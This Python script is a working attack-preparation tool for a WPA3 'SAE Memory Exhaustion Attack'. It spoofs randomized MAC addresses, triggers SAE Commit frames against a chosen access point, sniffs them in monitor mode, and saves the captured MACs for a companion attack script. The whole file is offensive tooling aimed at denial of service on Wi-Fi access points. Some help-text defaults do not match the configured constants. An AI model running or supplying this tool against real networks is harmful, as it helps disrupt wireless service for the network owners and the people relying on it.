#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
Known MAC Address Capture for SAE Memory Exhaustion Attack - v2.5 (2.4 / 5 / 6 GHz)
================================================================================
Captures the source MAC addresses of valid SAE Commit frames (algo=3, seqnum=1)
sent to a target WPA3 Access Point. Triggers single-frequency SAE connection
attempts with randomized Unicast MACs via wpa_supplicant and verifies the
resulting SAE Commit frames via both monitor sniffing and SAE transaction-2
replies from the target BSSID.
================================================================================
"""
import os
import sys
import json
import time
import random
import string
import argparse
import threading
import subprocess
from scapy.all import AsyncSniffer, Dot11, Dot11Auth

# ========================= DEFAULT CONFIGURATION =========================
MONITOR_IFACE    = "wlan0mon"                 # Monitor mode interface for sniffing
MANAGED_IFACE    = "wlan1"                    # Managed mode interface for wpa_supplicant
TARGET_SSID      = "Your_WiFi_Name"
TARGET_BSSID     = "AA:BB:CC:DD:EE:11".lower()
TARGET_BAND      = "2.4GHz"                   # Options: "2.4GHz", "5GHz", "6GHz"
TARGET_CHANNEL   = "1"                        # Channel number in the target band
REGDOM_COUNTRY   = "US"                       # Regulatory domain (must match AP country Information Element)
NUM_MACS         = 20
JSON_OUTPUT_FILE = "sae_params.json"
# =========================================================================


def run_cmd(cmd: list, timeout: int = 5) -> bool:
    """Executes a system command safely without shell injection."""
    try:
        res = subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=timeout)
        return res.returncode == 0
    except Exception:
        return False


def get_iw_interfaces() -> dict:
    """Returns a dictionary mapping interface names to their iw type (managed, monitor, etc.)."""
    interfaces = {}
    try:
        out = subprocess.check_output(["iw", "dev"], text=True, stderr=subprocess.DEVNULL)
        curr_iface = None
        for line in out.splitlines():
            line = line.strip()
            if line.startswith("Interface "):
                curr_iface = line.split()[1]
            elif line.startswith("type ") and curr_iface:
                interfaces[curr_iface] = line.split()[1]
    except Exception:
        pass
    return interfaces


def resolve_interfaces(mon_iface: str, mgd_iface: str, band: str) -> tuple:
    """Validates monitor and managed interfaces and auto-detects fallbacks if missing."""
    ifaces = get_iw_interfaces()
    if not ifaces:
        sys.exit("[!] No wireless interfaces found via 'iw dev'.")

    if mon_iface not in ifaces:
        mon_candidates = sorted(
            [k for k, v in ifaces.items() if v == "monitor" or k.endswith("mon")],
            reverse=(band.upper() in ("5GHZ", "6GHZ"))
        )
        if mon_candidates:
            print(f"[!] Monitor interface '{mon_iface}' not found, using '{mon_candidates[0]}'.")
            mon_iface = mon_candidates[0]
        else:
            sys.exit(f"[!] Monitor interface '{mon_iface}' does not exist. Available: {list(ifaces.keys())}")

    if mgd_iface not in ifaces or mgd_iface == mon_iface:
        mgd_candidates = sorted(
            [k for k in ifaces if k != mon_iface and not k.endswith("mon")],
            reverse=True
        )
        if mgd_candidates:
            print(f"[!] Managed interface '{mgd_iface}' unavailable, falling back to '{mgd_candidates[0]}'.")
            mgd_iface = mgd_candidates[0]
        else:
            sys.exit(
                f"[!] No second wireless interface available for wpa_supplicant (only {list(ifaces.keys())} found).\n"
                f"    Two adapters are required for active triggering (1x Monitor, 1x Managed)."
            )

    return mon_iface, mgd_iface


def get_unicast_rand_mac() -> str:
    """Generates a valid Locally Administered Unicast MAC address (Bit 0 = 0, Bit 1 = 1)."""
    b = [random.randint(0x00, 0xff) for _ in range(6)]
    b[0] = (b[0] & 0xfe) | 0x02
    return ":".join(f"{x:02x}" for x in b)


def get_freq(channel: str, band: str) -> int:
    """Converts channel number and band (2.4GHz, 5GHz, 6GHz) to center frequency in MHz."""
    ch = int(channel)
    band_norm = band.upper()
    if band_norm == "2.4GHZ":
        return 2484 if ch == 14 else 2407 + (ch * 5)
    elif band_norm == "5GHZ":
        return 5000 + (ch * 5)
    elif band_norm == "6GHZ":
        return 5935 if ch == 2 else 5950 + (ch * 5)
    raise ValueError(f"Unsupported band: {band}")


def get_80mhz_center(freq: int) -> int | None:
    """Returns the 80 MHz center1 frequency for common 5 GHz channels, or None if not applicable."""
    blocks = [
        (5180, 5240, 5210),  # Ch 36-48
        (5260, 5320, 5290),  # Ch 52-64 (DFS)
        (5500, 5560, 5530),  # Ch 100-112 (DFS)
        (5580, 5640, 5610),  # Ch 116-128 (DFS)
        (5660, 5720, 5690),  # Ch 132-144 (DFS)
        (5745, 5805, 5775),  # Ch 149-161
    ]
    for low, high, center in blocks:
        if low <= freq <= high:
            return center
    return None


def get_iface_channel_info(iface: str) -> str:
    """Reads the currently tuned channel/frequency string from 'iw dev <iface> info'."""
    try:
        out = subprocess.check_output(["iw", "dev", iface, "info"], text=True, stderr=subprocess.DEVNULL)
        for line in out.splitlines():
            line = line.strip()
            if line.startswith("channel "):
                return line
    except Exception:
        pass
    return "unknown"


def setup_monitor_iface(mon_iface: str, freq: int, channel: str, band: str, country: str):
    """Sets regulatory domain, configures monitor mode, and locks target frequency and bandwidth."""
    print(f"[*] Setting regulatory domain to '{country}' and configuring {mon_iface} on {freq} MHz (Channel {channel})...")
    run_cmd(["iw", "reg", "set", country])
    time.sleep(0.2)

    run_cmd(["ip", "link", "set", mon_iface, "down"])
    run_cmd(["iw", "dev", mon_iface, "set", "type", "monitor"])
    run_cmd(["ip", "link", "set", mon_iface, "up"])
    time.sleep(0.3)

    tuned = False
    if band.upper() == "5GHZ":
        center1 = get_80mhz_center(freq)
        if center1:
            tuned = run_cmd(["iw", "dev", mon_iface, "set", "freq", str(freq), "80", str(center1)])
        if not tuned:
            tuned = run_cmd(["iw", "dev", mon_iface, "set", "freq", str(freq), "HT40+"])

    if not tuned:
        tuned = (
            run_cmd(["iw", "dev", mon_iface, "set", "freq", str(freq), "HT20"])
            or run_cmd(["iw", "dev", mon_iface, "set", "freq", str(freq)])
            or run_cmd(["iw", "dev", mon_iface, "set", "channel", str(channel)])
        )
    time.sleep(0.2)

    ch_info = get_iface_channel_info(mon_iface)
    print(f"[*] Monitor interface {mon_iface} status: {ch_info}")
    if not tuned or (str(freq) not in ch_info and ch_info != "unknown"):
        print(
            f"[!] WARNING: {mon_iface} is not tuned to {freq} MHz (Channel {channel})!\n"
            f"    Verify that {mon_iface} supports this band/DFS channel and country '{country}'."
        )


def rotate_managed_mac_and_clean(iface: str) -> str:
    """Stops interfering processes, ensures managed mode, and assigns a fresh Unicast MAC."""
    run_cmd(["killall", "-9", "wpa_supplicant"])
    ctrl_path = f"/var/run/wpa_supplicant/{iface}"
    if os.path.exists(ctrl_path):
        try:
            os.remove(ctrl_path)
        except OSError:
            pass

    new_mac = get_unicast_rand_mac()
    run_cmd(["ip", "link", "set", iface, "down"])
    run_cmd(["iw", "dev", iface, "set", "type", "managed"])
    time.sleep(0.1)
    if not run_cmd(["ip", "link", "set", "dev", iface, "address", new_mac]):
        run_cmd(["macchanger", "-r", iface])
    run_cmd(["ip", "link", "set", iface, "up"])
    time.sleep(0.3)

    try:
        with open(f"/sys/class/net/{iface}/address", "r", encoding="utf-8") as f:
            return f.read().strip().lower()
    except Exception:
        return new_mac


def save_macs_to_json(filepath: str, band: str, mac_list: list):
    """Saves/merges captured known MACs into sae_params.json."""
    data = {}
    if os.path.exists(filepath):
        try:
            with open(filepath, "r", encoding="utf-8") as f:
                data = json.load(f)
        except Exception:
            data = {}

    if band not in data:
        data[band] = {"scalars": {}, "finites": {}, "known_macs": []}
    data[band]["known_macs"] = mac_list

    try:
        with open(filepath, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
        print(f"[+] Saved {len(mac_list)} MACs to '{filepath}' under '{band}.known_macs'.")
    except Exception as e:
        print(f"[!] Could not write JSON file '{filepath}': {e}")


def main():
    parser = argparse.ArgumentParser(description="Known MAC Address Capture for WPA3-SAE (2.4 / 5 / 6 GHz)")
    parser.add_argument("--monitor-iface", type=str, default=MONITOR_IFACE, help="Monitor interface (default: wlan1mon)")
    parser.add_argument("--managed-iface", type=str, default=MANAGED_IFACE, help="Managed interface (default: wlan2)")
    parser.add_argument("--ssid", type=str, default=TARGET_SSID, help="Target AP SSID")
    parser.add_argument("--bssid", type=str, default=TARGET_BSSID, help="Target AP BSSID")
    parser.add_argument("--band", type=str, choices=["2.4GHz", "5GHz", "6GHz"], default=TARGET_BAND, help="Target band")
    parser.add_argument("--channel", type=str, default=TARGET_CHANNEL, help="Target channel number")
    parser.add_argument("--country", type=str, default=REGDOM_COUNTRY, help="Regulatory domain country code (default: DE)")
    parser.add_argument("--num-macs", type=int, default=NUM_MACS, help="Number of unique MACs to capture")
    parser.add_argument("--json-out", type=str, default=JSON_OUTPUT_FILE, help="Output JSON file path")
    parser.add_argument("--ignore-bssid", action="store_true", help="Do not pin BSSID in wpa_supplicant or sniffer filter")
    parser.add_argument("--debug", action="store_true", help="Enable verbose wpa_supplicant (-dd) diagnostic output")
    args = parser.parse_args()

    if os.geteuid() != 0:
        sys.exit("[!] Root privileges required (sudo).")

    mon_iface, mgd_iface = resolve_interfaces(args.monitor_iface, args.managed_iface, args.band)
    ssid = args.ssid
    bssid = args.bssid.lower()
    band = args.band
    channel = args.channel
    num_macs = args.num_macs

    freq = get_freq(channel, band)
    # 6 GHz requires H2E (sae_pwe=1); 2.4/5 GHz work best with both HnP and H2E enabled (sae_pwe=0)
    sae_pwe_val = 1 if band == "6GHz" else 0
    pmf_val = 2 if band == "6GHz" else 1

    print("[*] Stopping NetworkManager and unblocking RF-kill...")
    run_cmd(["rfkill", "unblock", "all"])
    run_cmd(["systemctl", "stop", "NetworkManager"])
    run_cmd(["systemctl", "stop", "wpa_supplicant"])
    time.sleep(0.5)

    setup_monitor_iface(mon_iface, freq, channel, band, args.country)
    active_mac = rotate_managed_mac_and_clean(mgd_iface)

    captured_macs = set()
    state_lock = threading.Lock()
    attempt_state = {"mac": active_mac, "captured": False}

    def record_mac(mac: str, source: str):
        with state_lock:
            if mac not in captured_macs and len(captured_macs) < num_macs:
                captured_macs.add(mac)
                attempt_state["captured"] = True
                print(f"[+] Captured SAE Commit from {mac} via {source} (Total: {len(captured_macs)}/{num_macs})")

    def handle_packet(pkt):
        if pkt.haslayer(Dot11) and pkt.haslayer(Dot11Auth):
            # Authentication frame (type=0, subtype=11) using SAE (algo=3, seqnum=1)
            if pkt.type == 0 and pkt.subtype == 11 and pkt[Dot11Auth].algo == 3 and pkt[Dot11Auth].seqnum == 1:
                addr1 = pkt.addr1.lower() if pkt.addr1 else ""
                addr2 = pkt.addr2.lower() if pkt.addr2 else ""
                bssid_match = True if args.ignore_bssid else (addr1 == bssid)
                if (
                    bssid_match
                    and addr1
                    and addr2
                    and addr2 != addr1
                    and addr2 != bssid
                    and addr2 == attempt_state["mac"]
                ):
                    record_mac(addr2, f"sniffer:{mon_iface}")

    print(f"[*] Interfaces: Monitor={mon_iface} | Managed={mgd_iface} (initial MAC: {active_mac})")
    print(f"[*] Starting capture on {band} Channel {channel} ({freq} MHz)")
    print(f"[*] Target SSID: '{ssid}' | Target BSSID: {bssid} | SAE PWE: {sae_pwe_val}")

    conf_path = "/tmp/temp_known_macs.conf"
    attempt = 0

    try:
        while len(captured_macs) < num_macs:
            attempt += 1
            with state_lock:
                attempt_state["mac"] = active_mac
                attempt_state["captured"] = False

            password = ''.join(random.choices(string.ascii_letters + string.digits, k=12))
            bssid_line = "" if args.ignore_bssid else f"\n    bssid={bssid}"

            conf = f"""ctrl_interface=/var/run/wpa_supplicant
country={args.country}
sae_groups=19 20 21
sae_pwe={sae_pwe_val}

network={{
    ssid="{ssid}"
    scan_ssid=1{bssid_line}
    sae_password="{password}"
    key_mgmt=SAE
    proto=RSN
    ieee80211w={pmf_val}
    freq_list={freq}
}}
"""
            with open(conf_path, "w", encoding="utf-8") as f:
                f.write(conf)

            print(f"[*] Attempt {attempt} [{mgd_iface} @ {active_mac}]: triggering SAE Commit...")

            sniffer = AsyncSniffer(
                iface=mon_iface,
                prn=handle_packet,
                stop_filter=lambda _: attempt_state["captured"] or len(captured_macs) >= num_macs,
            )
            sniffer.start()
            time.sleep(0.25)

            wpa_cmd = ["wpa_supplicant", "-i", mgd_iface, "-c", conf_path]
            if args.debug:
                wpa_cmd.append("-dd")

            wpa = subprocess.Popen(
                wpa_cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )

            wpa_lines = []

            def read_wpa_output(proc, sta_mac):
                if not proc.stdout:
                    return
                for raw_line in proc.stdout:
                    line = raw_line.strip()
                    if not line:
                        continue
                    wpa_lines.append(line)
                    # AP responding with auth_type=3 auth_transaction=2 proves our SAE Commit (tx=1) arrived
                    if "auth_type=3" in line and "auth_transaction=2" in line:
                        if args.ignore_bssid or bssid in line.lower():
                            record_mac(sta_mac, f"sae-reply:{mgd_iface}")

            reader = threading.Thread(target=read_wpa_output, args=(wpa, active_mac), daemon=True)
            reader.start()

            deadline = time.time() + 6.0
            while time.time() < deadline and not attempt_state["captured"]:
                time.sleep(0.1)

            if wpa.poll() is None:
                wpa.terminate()
                try:
                    wpa.wait(timeout=2)
                except subprocess.TimeoutExpired:
                    wpa.kill()
            reader.join(timeout=1)

            if sniffer.running:
                try:
                    sniffer.stop()
                except Exception:
                    pass

            if len(captured_macs) == 0 and attempt in (1, 3):
                if wpa_lines:
                    tail_out = "\n".join(wpa_lines[-40:]) if len(wpa_lines) > 40 else "\n".join(wpa_lines)
                    print(f"[!] wpa_supplicant diagnostic (attempt {attempt}):\n{tail_out}\n")
                else:
                    print(f"[!] Diagnostic (attempt {attempt}): No wpa_supplicant output; verify channel {channel} / BSSID {bssid}.")

            active_mac = rotate_managed_mac_and_clean(mgd_iface)

        sorted_macs = sorted(captured_macs)
        save_macs_to_json(args.json_out, band, sorted_macs)

        band_suffix = band.upper().replace(".", "_")
        print("\n" + "=" * 60)
        print(f"Capture finished. Collected {len(sorted_macs)} unique MAC addresses.")
        print("Copy the following lines into wpa3_sae_formal_attacks_v2.py:")
        print(f"\nKNOWN_STA_MACS_{band_suffix} = [")
        for mac in sorted_macs:
            print(f'    "{mac}",')
        print("]")
        print("=" * 60 + "\n")

    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.")
        if captured_macs:
            save_macs_to_json(args.json_out, band, sorted(captured_macs))
    finally:
        if os.path.exists(conf_path):
            try:
                os.remove(conf_path)
            except OSError:
                pass
        print("[*] Restarting NetworkManager...")
        run_cmd(["systemctl", "start", "NetworkManager"])


if __name__ == "__main__":
    main()
